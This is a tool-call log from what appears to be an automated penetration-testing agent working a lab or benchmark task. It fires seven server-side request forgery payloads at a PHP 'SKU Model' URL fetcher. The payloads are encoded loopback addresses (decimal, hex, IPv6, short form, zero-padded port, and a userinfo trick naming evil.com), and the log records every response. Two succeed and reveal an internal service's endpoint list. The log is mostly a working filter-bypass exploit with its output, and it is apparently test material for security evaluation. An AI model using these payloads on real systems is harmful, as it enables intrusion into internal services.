# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-5
- **Identifier**: ssrf_port_bypass_7_payloads
- **Call ID**: 3JWcBae8V3eP3c3QbFtsMM3CeJT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 7
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
packet: |-
    POST /sku_url.php HTTP/1.1
    Host: 127.0.0.1:8081
    User-Agent: Mozilla/5.0
    Content-Type: application/x-www-form-urlencoded
    Accept: */*

    url={{PATH}}
paths: |-
    http%3A%2F%2F127.0.0.1%3A4455%40evil.com
    http%3A%2F%2F2130706433%3A4455%2F
    http%3A%2F%2F0x7f000001%3A4455%2F
    http%3A%2F%2F127.0.0.1%3A04455%2F
    http%3A%2F%2F%5B%3A%3A1%5D%3A4455%2F
    http%3A%2F%2F127.1%3A4455%2F
    http%3A%2F%2Flocalhost%3A4455%2F
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 7
[info] Concurrency: 7, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/7] http%3A%2F%2F127.0.0.1%3A4455%40evil.com -> Status: 200, Size: 620 bytes
[info] [3/7] http%3A%2F%2F0x7f000001%3A4455%2F -> Status: 200, Size: 746 bytes
[info] [7/7] http%3A%2F%2Flocalhost%3A4455%2F -> Status: 200, Size: 1139 bytes
[info] [5/7] http%3A%2F%2F%5B%3A%3A1%5D%3A4455%2F -> Status: 200, Size: 736 bytes
[info] [4/7] http%3A%2F%2F127.0.0.1%3A04455%2F -> Status: 200, Size: 1140 bytes
[info] [2/7] http%3A%2F%2F2130706433%3A4455%2F -> Status: 200, Size: 746 bytes
[info] [6/7] http%3A%2F%2F127.1%3A4455%2F -> Status: 200, Size: 736 bytes
[info] === Batch Request Summary ===
[info] Total: 7, Success: 7, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3639102509.txt
[info] === Batch HTTP Request Results ===
Total Requests: 7
Successful: 7
Filtered: 0
Errors: 0

--- Request #1 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%40evil.com
Status: 200
Size: 620 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:08:49 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 620

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455@evil.com" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid port. Only connections to port 4455 are allowed.
        </div>
    

</body>
</html>


--- Request #3 ---
Path: http%3A%2F%2F0x7f000001%3A4455%2F
Status: 200
Size: 746 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:08:49 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 746

<br />
<b>Warning</b>:  file_get_contents(http://0x7f000001:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://0x7f000001:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #7 ---
Path: http%3A%2F%2Flocalhost%3A4455%2F
Status: 200
Size: 1139 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:08:49 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1139

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://localhost:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            SKU Model Service is running on port 4455. <br/><br/>Sku Service Remote Function - BETA Documentation.<br/><br/><strong>Transfer</strong> - Allow you to view transfer between SKU<br/><ul><li>http://127.0.0.1:4455/sku_transfer</li></ul><strong>Validate</strong> - Allow you to validate a SKU number<br/><ul><li>http://127.0.0.1:4455/sku_validation</li></ul><strong>Process</strong> - Allow you to upload and process an SKU number with a valid blob data<br/><li>Method: POST</li><li>Parameters:  data JPG file of the SKU number. </li><ul><li>http://127.0.0.1:4455/sku_process</li></ul>
        </div>
    

</body>
</html>


--- Request #5 ---
Path: http%3A%2F%2F%5B%3A%3A1%5D%3A4455%2F
Status: 200
Size: 736 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:08:49 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 736

<br />
<b>Warning</b>:  file_get_contents(http://[::1]:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://[::1]:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #4 ---
Path: http%3A%2F%2F127.0.0.1%3A04455%2F
Status: 200
Size: 1140 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:08:49 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1140

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:04455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            SKU Model Service is running on port 4455. <br/><br/>Sku Service Remote Function - BETA Documentation.<br/><br/><strong>Transfer</strong> - Allow you to view transfer between SKU<br/><ul><li>http://127.0.0.1:4455/sku_transfer</li></ul><strong>Validate</strong> - Allow you to validate a SKU number<br/><ul><li>http://127.0.0.1:4455/sku_validation</li></ul><strong>Process</strong> - Allow you to upload and process an SKU number with a valid blob data<br/><li>Method: POST</li><li>Parameters:  data JPG file of the SKU number. </li><ul><li>http://127.0.0.1:4455/sku_process</li></ul>
        </div>
    

</body>
</html>


--- Request #2 ---
Path: http%3A%2F%2F2130706433%3A4455%2F
Status: 200
Size: 746 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:08:49 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 746

<br />
<b>Warning</b>:  file_get_contents(http://2130706433:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://2130706433:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #6 ---
Path: http%3A%2F%2F127.1%3A4455%2F
Status: 200
Size: 736 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:08:49 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 736

<br />
<b>Warning</b>:  file_get_contents(http://127.1:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.1:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      http%3A%2F%2F127.0.0.1%3A4455%40evil.com           200      620       
[info] 3      http%3A%2F%2F0x7f000001%3A4455%2F                  200      746       
[info] 7      http%3A%2F%2Flocalhost%3A4455%2F                   200      1139      
[info] 5      http%3A%2F%2F%5B%3A%3A1%5D%3A4455%2F               200      736       
[info] 4      http%3A%2F%2F127.0.0.1%3A04455%2F                  200      1140      
[info] 2      http%3A%2F%2F2130706433%3A4455%2F                  200      746       
[info] 6      http%3A%2F%2F127.1%3A4455%2F                       200      736       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
